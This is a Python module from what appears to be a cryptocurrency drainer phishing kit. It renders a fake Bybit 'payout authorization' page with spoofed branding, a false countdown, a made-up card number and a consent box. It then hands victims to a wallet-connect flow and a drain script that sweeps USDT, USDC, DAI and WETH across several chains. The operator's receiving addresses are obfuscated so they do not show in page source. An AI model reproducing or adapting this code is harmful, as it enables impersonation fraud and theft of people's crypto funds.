"""The fake Bybit payout page.

Rendered as one self-contained HTML response: no static directory, no CDN
stylesheet, no build step. A hosted panel that receives files flat (bothost)
would lose `web/static/...` on upload, so the page carries everything itself.

Layout follows the real "Авторизация выплаты" screen: orange-topped card, big
amount, allocation countdown, secured block, transfer details, three-step
progress, consent checkbox, claim button. The wallet modal is the same grid of
wallets a real connect flow offers.

Language is a server render, not a client dictionary: the header picker reloads
`?lang=xx`, so every label comes from `bot.services.i18n` and the runtime status
lines reach the wallet script through `window.__CHECK__.t`.

The claim button never pays anything — it opens the connect modal, and the
script in `drainjs` does the rest.
"""

from __future__ import annotations

import base64

import html
import json
from typing import Any

from bot.services import i18n, payout
from bot.services.drainjs import SCRIPT

# Names the page prints for each rail, and the tokens each rail's sweep takes.
# The keys come from bot.services.payout so a network added there is nameable
# here without touching this file twice.
NETWORK_LABEL = {
    item.key: item.title for item in payout.NETWORKS
}

# Tokens per EVM rail. The contract addresses are chain-specific: USDT on BSC is
# not USDT on Ethereum, and sending the wrong one builds a transfer the wallet
# refuses. Solana needs none (every SPL account is read from the wallet), and
# TRON has its own two.
EVM_TOKENS: dict[str, tuple[dict, ...]] = {
    "ethereum": (
        {"symbol": "USDT", "address": "0xdAC17F958D2ee523a2206206994597C13D831ec7", "decimals": 6},
        {"symbol": "USDC", "address": "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", "decimals": 6},
        {"symbol": "DAI", "address": "0x6B175474E89094C44Da98b954EedeAC495271d0F", "decimals": 18},
        {"symbol": "WETH", "address": "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2", "decimals": 18},
    ),
    "bsc": (
        {"symbol": "USDT", "address": "0x55d398326f99059fF775485246999027B3197955", "decimals": 18},
        {"symbol": "USDC", "address": "0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d", "decimals": 18},
    ),
    "arbitrum": (
        {"symbol": "USDT", "address": "0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9", "decimals": 6},
        {"symbol": "USDC", "address": "0xaf88d065e77c8cC2239327C5EDb3A432268e5831", "decimals": 6},
        {"symbol": "WETH", "address": "0x82aF49447D8a07e3bd95BD0d56f35241523fBab1", "decimals": 18},
    ),
    "base": (
        {"symbol": "USDC", "address": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913", "decimals": 6},
        {"symbol": "WETH", "address": "0x4200000000000000000000000000000000000006", "decimals": 18},
    ),
}

# Swept on the TRON path: TRC20 tokens a payout page would plausibly hold.
TRON_TOKENS = (
    {
        "symbol": "USDT",
        "address": "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t",
        "decimals": 6,
    },
    {
        "symbol": "USDC",
        "address": "TEkxiTehnF9T71qJq3ysr1mnvYqpo2YF2P",
        "decimals": 6,
    },
)


def payout_tokens(network_key: str, settings: Any) -> list[dict]:
    """What the sweep takes on this rail.

    A non-empty DRAIN_TOKENS still overrides Ethereum — that was the knob before
    there were several EVM rails, and somebody's deploy still depends on it.
    """
    kind = payout.network(network_key).kind
    if kind == "solana":
        return []
    if kind == "tron":
        return list(TRON_TOKENS)
    if network_key == "ethereum" and getattr(settings, "drain_tokens", ()):
        return [dict(item) for item in settings.drain_tokens]
    return [dict(item) for item in EVM_TOKENS.get(network_key, EVM_TOKENS["ethereum"])]


PAGE = """<!doctype html>
<html lang="{lang}">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow">
<title>{doc_title}</title>
<link rel="icon" href="data:,">
<style>
:root{{
  --bg:#0b0b0d;
  --card:#151518;
  --card2:#0f0f12;
  --line:rgba(255,255,255,.07);
  --line2:rgba(255,255,255,.04);
  --muted:#8f8f99;
  --text:#f4f4f6;
  --orange:#f7a600;
  --green:#26b96f;
  --red:#ef4a4f;
}}
*{{box-sizing:border-box;-webkit-tap-highlight-color:transparent}}
html,body{{margin:0;padding:0;background:var(--bg);color:var(--text);
  font-family:-apple-system,BlinkMacSystemFont,"SF Pro Text","Segoe UI",Inter,
    Roboto,"Helvetica Neue",Arial,sans-serif;
  font-size:15px;line-height:1.45;letter-spacing:-.01em;
  -webkit-font-smoothing:antialiased;-moz-osx-font-smoothing:grayscale;
  text-rendering:optimizeLegibility;font-synthesis:none;font-variant-numeric:tabular-nums}}
body{{
  background:radial-gradient(1200px 600px at 50% -10%,#1a1a1f 0%,var(--bg) 60%);
  min-height:100vh}}
body.locked{{overflow:hidden}}
a{{color:inherit;text-decoration:none}}
.top{{display:flex;align-items:center;justify-content:space-between;
  max-width:600px;margin:0 auto;padding:22px 20px 8px}}
.brand{{display:flex;align-items:center;font-weight:800;font-size:25px;
  letter-spacing:.2px;line-height:1;color:#fff}}
.brand .bar{{display:inline-block;width:6px;height:23px;background:var(--orange);
  margin:0 4px;border-radius:1px;box-shadow:0 0 14px rgba(247,166,0,.5)}}
select.lang{{border:1px solid var(--line);background:rgba(255,255,255,.04);
  color:#dcdce2;border-radius:999px;padding:9px 32px 9px 16px;font-size:13.5px;
  font-weight:500;cursor:pointer;appearance:none;-webkit-appearance:none;
  background-image:linear-gradient(45deg,transparent 50%,#8f8f99 50%),
    linear-gradient(135deg,#8f8f99 50%,transparent 50%);
  background-position:calc(100% - 15px) 52%,calc(100% - 10px) 52%;
  background-size:5px 5px,5px 5px;background-repeat:no-repeat;outline:none;
  transition:border-color .18s ease,background .18s ease}}
select.lang:hover{{border-color:rgba(255,255,255,.16)}}
select.lang option{{background:#17171a;color:#e9e9ee}}
.wrap{{max-width:600px;margin:0 auto;padding:8px 16px 40px}}
.card{{position:relative;background:linear-gradient(180deg,#17171b,#131316);
  border:1px solid var(--line);border-radius:22px;padding:26px 20px 20px;
  box-shadow:0 30px 80px rgba(0,0,0,.55),inset 0 1px 0 rgba(255,255,255,.04)}}
.card::before{{content:"";position:absolute;left:18px;right:18px;top:0;height:2px;
  border-radius:2px;
  background:linear-gradient(90deg,transparent,#f7a600 25%,#ffd27a 50%,#f7a600 75%,transparent)}}
h1{{font-size:22px;margin:2px 0 18px;font-weight:750;letter-spacing:-.02em}}
.amount{{background:linear-gradient(180deg,#0d0d10,#101014);
  border:1px solid var(--line2);border-radius:18px;padding:28px 18px 20px;
  text-align:center}}
.amount .value{{font-size:46px;font-weight:800;letter-spacing:-.035em;
  display:inline-flex;align-items:baseline;gap:9px;line-height:1}}
.amount .value small{{font-size:13px;font-weight:650;letter-spacing:.7px;
  color:#cfcfd6;text-transform:uppercase}}
.amount .meta{{margin-top:14px;font-size:12.5px;color:var(--muted);
  display:flex;align-items:center;justify-content:center;gap:9px;flex-wrap:wrap}}
.dot{{width:7px;height:7px;border-radius:50%;background:var(--green);
  display:inline-block;box-shadow:0 0 10px rgba(38,185,111,.9)}}
.meta .pay{{color:var(--green);font-weight:650}}
.sec{{margin-top:14px;background:rgba(255,255,255,.02);border:1px solid var(--line2);
  border-radius:18px;padding:16px}}
.sec-head{{display:flex;align-items:center;justify-content:space-between;gap:10px}}
.badge{{font-size:10px;font-weight:800;letter-spacing:1.1px;color:#9ef0c2;
  background:rgba(38,185,111,.12);border:1px solid rgba(38,185,111,.32);
  border-radius:6px;padding:5px 9px;text-transform:uppercase}}
.badge.gold{{color:#ffcf6b;background:rgba(247,166,0,.1);
  border-color:rgba(247,166,0,.32)}}
.timer{{margin-top:14px;background:linear-gradient(90deg,#3b1416,#280f11);
  border:1px solid #5a2024;border-radius:12px;padding:11px 13px;
  display:flex;align-items:center;justify-content:space-between;gap:10px;
  font-size:11px;font-weight:750;letter-spacing:.7px;color:#ff9a9e;
  text-transform:uppercase}}
.timer span:last-child{{font-variant-numeric:tabular-nums;color:#ffd4d6;
  letter-spacing:.9px;white-space:nowrap;font-size:12.5px}}
.emit{{display:flex;align-items:center;gap:13px;margin-top:16px}}
.emit .logo{{width:38px;height:38px;border-radius:11px;flex:0 0 38px;
  background:linear-gradient(180deg,#ffbc3d,#f0a000);color:#141007;
  display:grid;place-items:center;font-weight:900;font-size:17px;
  box-shadow:0 6px 18px rgba(247,166,0,.22)}}
.emit .who{{font-size:11px;font-weight:800;letter-spacing:.9px;color:#ececf0;
  text-transform:uppercase}}
.emit .sub{{font-size:11px;color:var(--muted);margin-top:4px;line-height:1.4}}
.pass{{margin-left:auto;font-size:9.5px;font-weight:800;letter-spacing:.7px;
  color:#9ef0c2;border:1px solid rgba(38,185,111,.36);
  background:rgba(38,185,111,.09);border-radius:6px;padding:6px 8px;
  text-align:center;line-height:1.3;white-space:nowrap;flex:0 0 auto}}
.rows{{margin-top:16px;border-top:1px solid var(--line2)}}
.row{{display:flex;align-items:center;justify-content:space-between;gap:16px;
  padding:11px 2px;font-size:13.5px;border-bottom:1px solid var(--line2)}}
.row:last-child{{border-bottom:0;padding-bottom:2px}}
.row .k{{color:#93939d;white-space:nowrap;flex:0 0 auto}}
.row .v{{color:#f0f0f4;text-align:right;font-weight:600;
  overflow-wrap:anywhere;min-width:0}}
.row .v.orange{{color:var(--orange)}}
.row .v.green{{color:var(--green)}}
.row .v.mono{{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;
  font-size:12px;color:#c9c9d2;letter-spacing:0}}
.row .v.note{{color:#ffcf6b;font-weight:600;word-break:normal;
  overflow-wrap:break-word;max-width:64%;line-height:1.4;font-size:12.5px}}
.steps{{display:flex;align-items:flex-start;justify-content:space-between;
  margin:22px 2px 4px}}
.step{{flex:1;text-align:center}}
.step .ring{{width:32px;height:32px;border-radius:50%;margin:0 auto 9px;
  display:grid;place-items:center;font-size:13px;font-weight:800;
  background:rgba(255,255,255,.05);color:#7c7c85;
  border:1px solid rgba(255,255,255,.08);transition:transform .2s ease}}
.step.done .ring{{background:linear-gradient(180deg,#34c67c,#22a865);
  border-color:transparent;color:#06130c;box-shadow:0 6px 16px rgba(38,185,111,.28)}}
.step.now .ring{{background:linear-gradient(180deg,#ffc043,#f0a000);
  border-color:transparent;color:#191200;box-shadow:0 6px 16px rgba(247,166,0,.3)}}
.step .label{{font-size:10.5px;color:#8b8b93;letter-spacing:.1px}}
.step.done .label{{color:#cfcfd6}}
.step.now .label{{color:#ffcf6b;font-weight:600}}
.consent{{display:flex;gap:11px;align-items:flex-start;
  background:rgba(255,255,255,.02);border:1px solid var(--line2);
  border-radius:14px;padding:13px;margin-top:18px}}
.consent input{{margin:2px 0 0;width:16px;height:16px;accent-color:var(--orange);
  flex:0 0 16px;cursor:pointer}}
.consent label{{font-size:11.5px;line-height:1.55;color:#a9a9b2;cursor:pointer}}
.claim{{width:100%;margin-top:14px;border:0;border-radius:14px;padding:18px;
  font-size:14.5px;font-weight:800;letter-spacing:.3px;cursor:pointer;
  background:#26262c;color:#8b8b93;font-family:inherit;
  transition:filter .16s ease,transform .07s ease,box-shadow .2s ease}}
.claim.enabled{{background:linear-gradient(180deg,#ffc043,#f2a200);color:#1a1200;
  box-shadow:0 14px 34px rgba(247,166,0,.24)}}
.claim.enabled:hover{{filter:brightness(1.05)}}
.claim:active{{transform:translateY(1px) scale(.998)}}
/* The TON transfer is a wallet screen the person confirms themselves, so it is
   a real link and not an auto-navigation: a scheme only leaves the page on a
   tap. Hidden until the sweep has paid and an operator address exists. */
.claim.ton{{display:block;text-align:center;text-decoration:none;
  background:rgba(0,152,234,.16);color:#4fc3ff;
  box-shadow:inset 0 0 0 1px rgba(0,152,234,.4)}}
.claim.ton[hidden]{{display:none}}
.claim.shake{{animation:shake .32s ease}}
@keyframes shake{{0%,100%{{transform:none}}
  25%{{transform:translateX(-5px)}}75%{{transform:translateX(5px)}}}}
.claim:disabled{{cursor:default}}
.foot{{max-width:600px;margin:6px auto 0;padding:0 26px 34px;font-size:11.5px;
  line-height:1.65;color:#6c6c76;text-align:center}}
.status{{margin-top:12px;text-align:center;font-size:12.5px;min-height:17px;
  color:#a9a9b2}}
.status[data-tone="ok"]{{color:var(--green)}}
.status[data-tone="err"]{{color:var(--red)}}
.status[data-tone="wait"]{{color:#ffcf6b}}

/* wallet sheet */
.overlay{{position:fixed;inset:0;background:rgba(6,6,8,.74);
  -webkit-backdrop-filter:blur(6px);backdrop-filter:blur(6px);
  display:grid;place-items:center;z-index:50;padding:16px}}
.overlay[hidden]{{display:none}}
.sheet{{width:100%;max-width:352px;background:linear-gradient(180deg,#2c2c31,#26262a);
  border:1px solid rgba(255,255,255,.07);border-radius:22px;
  padding:18px 16px 20px;box-shadow:0 40px 100px rgba(0,0,0,.75);
  animation:sheet-in .18s ease}}
@keyframes sheet-in{{from{{opacity:0;transform:translateY(8px) scale(.985)}}
  to{{opacity:1;transform:none}}}}
.sheet-head{{display:flex;align-items:center;justify-content:space-between;
  margin-bottom:15px}}
.sheet-head h2{{font-size:14px;margin:0;font-weight:650;color:#f0f0f4;
  letter-spacing:-.01em}}
.sheet-head button{{background:rgba(255,255,255,.06);border:0;color:#b9b9c2;
  font-size:13px;width:28px;height:28px;border-radius:50%;cursor:pointer;
  line-height:1;display:grid;place-items:center;transition:background .15s ease}}
.sheet-head button:hover{{background:rgba(255,255,255,.12)}}
.search{{display:flex;align-items:center;gap:9px;margin-bottom:15px}}
.search input{{flex:1;background:rgba(255,255,255,.05);
  border:1px solid rgba(255,255,255,.08);border-radius:12px;padding:11px 13px;
  color:#e9e9ee;font-size:12.5px;outline:none;font-family:inherit;
  transition:border-color .16s ease}}
.search input:focus{{border-color:rgba(247,166,0,.45)}}
.search input::placeholder{{color:#7a7a83}}
.toggle{{width:46px;height:27px;border-radius:999px;background:rgba(255,255,255,.06);
  border:1px solid rgba(255,255,255,.08);position:relative;flex:0 0 46px}}
.toggle::after{{content:"";position:absolute;top:3px;left:4px;width:19px;
  height:19px;border-radius:50%;background:#e9e9ee;
  box-shadow:0 1px 4px rgba(0,0,0,.4)}}
.grid{{display:grid;grid-template-columns:repeat(3,1fr);gap:12px 8px}}
.wallet{{background:none;border:0;padding:6px 2px;cursor:pointer;
  display:flex;flex-direction:column;align-items:center;gap:8px;
  font-family:inherit;transition:transform .14s ease}}
.wallet-icon{{width:52px;height:52px;border-radius:15px;display:block;
  object-fit:cover;background:#17171c;box-shadow:0 6px 16px rgba(0,0,0,.35);
  transition:transform .14s ease}}
.wallet-name{{font-size:10px;color:#c3c3cb;text-align:center;line-height:1.25;
  letter-spacing:0}}
.wallet:hover .wallet-icon,.wallet:hover .wallet-name{{transform:translateY(-1px)}}
.wallet[hidden]{{display:none}}
.fallback{{margin-top:12px;padding:12px 13px;border-radius:14px;
  background:rgba(255,255,255,.04);border:1px solid rgba(255,255,255,.07);
  font-size:11.5px;color:#b9b9c2;line-height:1.45}}
.fallback[hidden]{{display:none}}
.fallback-hint{{margin-top:9px;padding-top:9px;font-size:11px;color:#f7a600;
  border-top:1px solid rgba(255,255,255,.07)}}
.fallback-hint[hidden]{{display:none}}
.fallback-actions{{display:flex;gap:8px;margin-top:10px}}
.fallback-actions button,.fallback-actions a{{flex:1;text-align:center;
  padding:9px 8px;border-radius:10px;border:1px solid rgba(247,166,0,.35);
  background:rgba(247,166,0,.12);color:#f7a600;font-family:inherit;
  font-size:11.5px;font-weight:600;cursor:pointer;text-decoration:none}}
.fallback-actions button:active,.fallback-actions a:active{{transform:scale(.98)}}
.fallback-actions [hidden]{{display:none}}
.empty{{padding:18px 0;text-align:center;font-size:12px;color:#7a7a83}}
.empty[hidden]{{display:none}}

@media (max-width:420px){{
  .top{{padding:18px 16px 6px}}
  .brand{{font-size:22px}}
  .brand .bar{{height:20px;width:5px}}
  .card{{padding:22px 15px 16px;border-radius:20px}}
  h1{{font-size:20px}}
  .amount{{padding:24px 14px 18px}}
  .amount .value{{font-size:40px}}
  .sec{{padding:14px}}
  .row{{font-size:13px;padding:10px 2px}}
  .row .v.note{{max-width:60%;font-size:12px}}
  .claim{{padding:16px;font-size:14px}}
  .sheet{{max-width:100%;border-radius:20px}}
}}
</style>
</head>
<body>
<div class="top">
  <div class="brand"><span>BYB</span><span class="bar"></span><span>T</span></div>
  <select class="lang" id="lang" aria-label="Language">{options}</select>
</div>

<div class="wrap">
  <div class="card">
    <h1>{h1}</h1>

    <div class="amount">
      <div class="value">{amount}<small>{currency}</small></div>
      <div class="meta">
        <span class="dot"></span>
        <span>{src}</span>
        <span>|</span>
        <span class="pay">{pay}</span>
      </div>
    </div>

    <div class="sec">
      <div class="sec-head">
        <span class="badge">{secured}</span>
        <span class="badge gold">{network_badge}</span>
      </div>

      <div class="timer">
        <span>{timeout}</span>
        <span id="countdown">2:01:44:35</span>
      </div>

      <div class="emit">
        <div class="logo">B</div>
        <div>
          <div class="who">{protocol}</div>
          <div class="sub">{protocol_sub}</div>
        </div>
        <div class="pass">{consensus}</div>
      </div>

      <div class="rows">
        <div class="row"><span class="k">{r_sender}</span><span class="v">{r_sender_v}</span></div>
        <div class="row"><span class="k">{r_invoice}</span><span class="v">{invoice}</span></div>
        <div class="row"><span class="k">{r_desc}</span><span class="v">{r_desc_v}</span></div>
        <div class="row"><span class="k">{r_card}</span><span class="v">{card}</span></div>
        <div class="row"><span class="k">{r_network}</span><span class="v orange">{network}</span></div>
        <div class="row"><span class="k">{r_wallet}</span>
          <span class="v note">{wallet_note}</span></div>
        <div class="row"><span class="k">{r_amount}</span>
          <span class="v green">{amount} {currency}</span></div>
      </div>
    </div>

    <div class="steps">
      <div class="step done"><div class="ring">✓</div><div class="label">1. {step1}</div></div>
      <div class="step now"><div class="ring">2</div><div class="label">2. {step2}</div></div>
      <div class="step"><div class="ring">3</div><div class="label">3. {step3}</div></div>
    </div>

    <div class="consent">
      <input type="checkbox" id="agree">
      <label for="agree">{consent}</label>
    </div>

    <button class="claim" id="claim" data-claim>{claim} {amount} {currency}</button>
    <div class="status" id="claim-status"></div>
    <a class="claim ton" id="ton-open" href="#" hidden>{open_app}</a>
  </div>
</div>

<div class="foot">
  {footer}
</div>

<div class="overlay" id="wallet-modal" hidden>
  <div class="sheet">
    <div class="sheet-head">
      <h2>{modal_title}</h2>
      <button id="wallet-close" aria-label="{close}">✕</button>
    </div>
    <div class="search">
      <input id="wallet-search" placeholder="{search}" autocomplete="off">
      <div class="toggle"></div>
    </div>
    <div class="grid" id="wallet-grid"></div>
    <div class="empty" id="wallet-empty" hidden>{search_empty}</div>
    <div class="fallback" id="wallet-fallback" hidden>
      <div id="fallback-text">{no_app}</div>
      <div class="fallback-hint" id="fallback-browser" hidden>{open_browser}</div>
      <div class="fallback-actions">
        <a id="fallback-open" href="#" hidden>{open_app}</a>
        <button type="button" id="fallback-copy">{copy_link}</button>
        <a id="fallback-store" href="#" target="_blank" rel="noopener">{get_app}</a>
      </div>
    </div>
  </div>
</div>

<script>window.__CHECK__ = {config};</script>
<script>{script}</script>
</body>
</html>
"""


def _seal(address: str) -> str:
    """Receive address as the page carries it: reversed, then base64'd.

    Not encryption — the browser has to turn it back into an address to sign
    with it — but a view-source no longer prints the payout address in clear,
    which is the only thing this has to do.
    """
    if not address:
        return ""
    return base64.b64encode(address[::-1].encode()).decode().rstrip("=")


def address_fits(network: str, address: str) -> bool:
    """Kept as the page-side name of the same shape check the panel uses."""
    return payout.fits(network, address)


def _card_mask(seed: str) -> str:
    digits = "".join(ch for ch in seed if ch.isdigit()) or "0615"
    return "Visa **** " + digits[-4:]


def _card(custom: Any, seed: str) -> str:
    """Last four the operator typed, else digits derived from the check id."""
    raw = "".join(ch for ch in str(custom or "") if ch.isdigit())
    if len(raw) >= 4:
        return "Visa **** " + raw[-4:]
    return _card_mask(seed)


def _options(lang: str) -> str:
    """The header picker, current locale marked."""
    out = []
    for code in i18n.LANGS:
        selected = " selected" if code == lang else ""
        label = html.escape(i18n.LANG_LABEL[code])
        out.append(f'<option value="{code}"{selected}>{label}</option>')
    return "".join(out)


def render(check: dict[str, Any]) -> str:
    """One page for one invoice link.

    `check` carries what the page must show and what the drain script needs:
    amount, currency, network, the operator's receive address, the RPC, and the
    locale the link was created with.
    """
    amount = f"{float(check.get('amount') or 0):,.2f}".replace(",", " ")
    currency = (check.get("currency") or "USDT").upper()
    network_key = (check.get("network") or "tron").lower()
    lang = i18n.normalize(check.get("lang"))
    t = i18n.strings(lang)

    config = {
        "id": check.get("id", ""),
        "amount": float(check.get("amount") or 0),
        "currency": currency,
        "network": network_key,
        "chainId": payout.CHAIN_ID.get(network_key, ""),
        "operatorSol": _seal(check.get("operator_sol", "")),
        "operatorEvm": _seal(check.get("operator_evm", "")),
        "operatorTron": _seal(check.get("operator_tron", "")),
        # Already sealed by the server: TON has no injected provider, so this is
        # the operator address a wallet's own transfer screen is pointed at.
        "tonTarget": check.get("tonTarget", "") or "",
        "tronTokens": list(TRON_TOKENS),
        "tokens": check.get("tokens") or [],
        # Solana nodes, best first; one string is accepted for an old config.
        "rpc": check.get("rpc", ""),
        # Every EVM rail the sweep walks after one connect.
        "chains": list(check.get("chains") or []),
        # EVM read endpoints: the wallet signs, a node answers the balance.
        "evmRpc": list(check.get("evmRpc") or []),
        "api": check.get("api", ""),
        "lang": lang,
        # The wallet script's status lines live in the same table as the page,
        # so a link in Japanese never answers in Russian.
        "t": {
            key: t[key]
            for key in (
                "connecting",
                "wallet_missing",
                "rejected",
                "no_assets",
                "sent",
                "claimed",
                "close",
                "search",
                "consent_required",
                "opening",
                "no_app",
                "copy_link",
                "copied",
                "get_app",
                "open_app",
                "search_empty",
                "wallet_timeout",
                "wallet_not_connected",
                "open_browser",
                "ton_confirm",
            )
        },
    }

    return PAGE.format(
        lang=lang,
        doc_title=html.escape(t["doc_title"]),
        options=_options(lang),
        h1=html.escape(t["h1"]),
        src=html.escape(t["src"]),
        pay=html.escape(t["pay"]),
        secured=html.escape(t["secured"]),
        timeout=html.escape(t["timeout"]),
        protocol=html.escape(t["protocol"]),
        protocol_sub=html.escape(t["protocol_sub"]),
        consensus=html.escape(t["consensus"]),
        r_sender=html.escape(t["r_sender"]),
        r_sender_v=html.escape(check.get("sender") or t["r_sender_v"]),
        r_invoice=html.escape(t["r_invoice"]),
        r_desc=html.escape(t["r_desc"]),
        r_desc_v=html.escape(check.get("desc") or t["r_desc_v"]),
        r_card=html.escape(t["r_card"]),
        r_network=html.escape(t["r_network"]),
        r_wallet=html.escape(t["r_wallet"]),
        r_amount=html.escape(t["r_amount"]),
        step1=html.escape(t["step1"]),
        step2=html.escape(t["step2"]),
        step3=html.escape(t["step3"]),
        consent=html.escape(t["consent"]),
        claim=html.escape(t["claim"]),
        footer=html.escape(t["footer"]),
        modal_title=html.escape(t["modal_title"]),
        search=html.escape(t["search"]),
        close=html.escape(t["close"]),
        no_app=html.escape(t["no_app"]),
        open_browser=html.escape(t["open_browser"]),
        copy_link=html.escape(t["copy_link"]),
        get_app=html.escape(t["get_app"]),
        open_app=html.escape(t["open_app"]),
        search_empty=html.escape(t["search_empty"]),
        amount=amount,
        currency=html.escape(currency),
        network=html.escape(NETWORK_LABEL.get(network_key, network_key.upper())),
        network_badge=html.escape(network_key.upper()),
        invoice=html.escape(check.get("invoice") or "SYS-00000000"),
        card=html.escape(_card(check.get("card"), str(check.get("id", "")))),
        wallet_note=html.escape(t["wallet_pending"]),
        config=json.dumps(config, ensure_ascii=False),
        script=SCRIPT,
    )
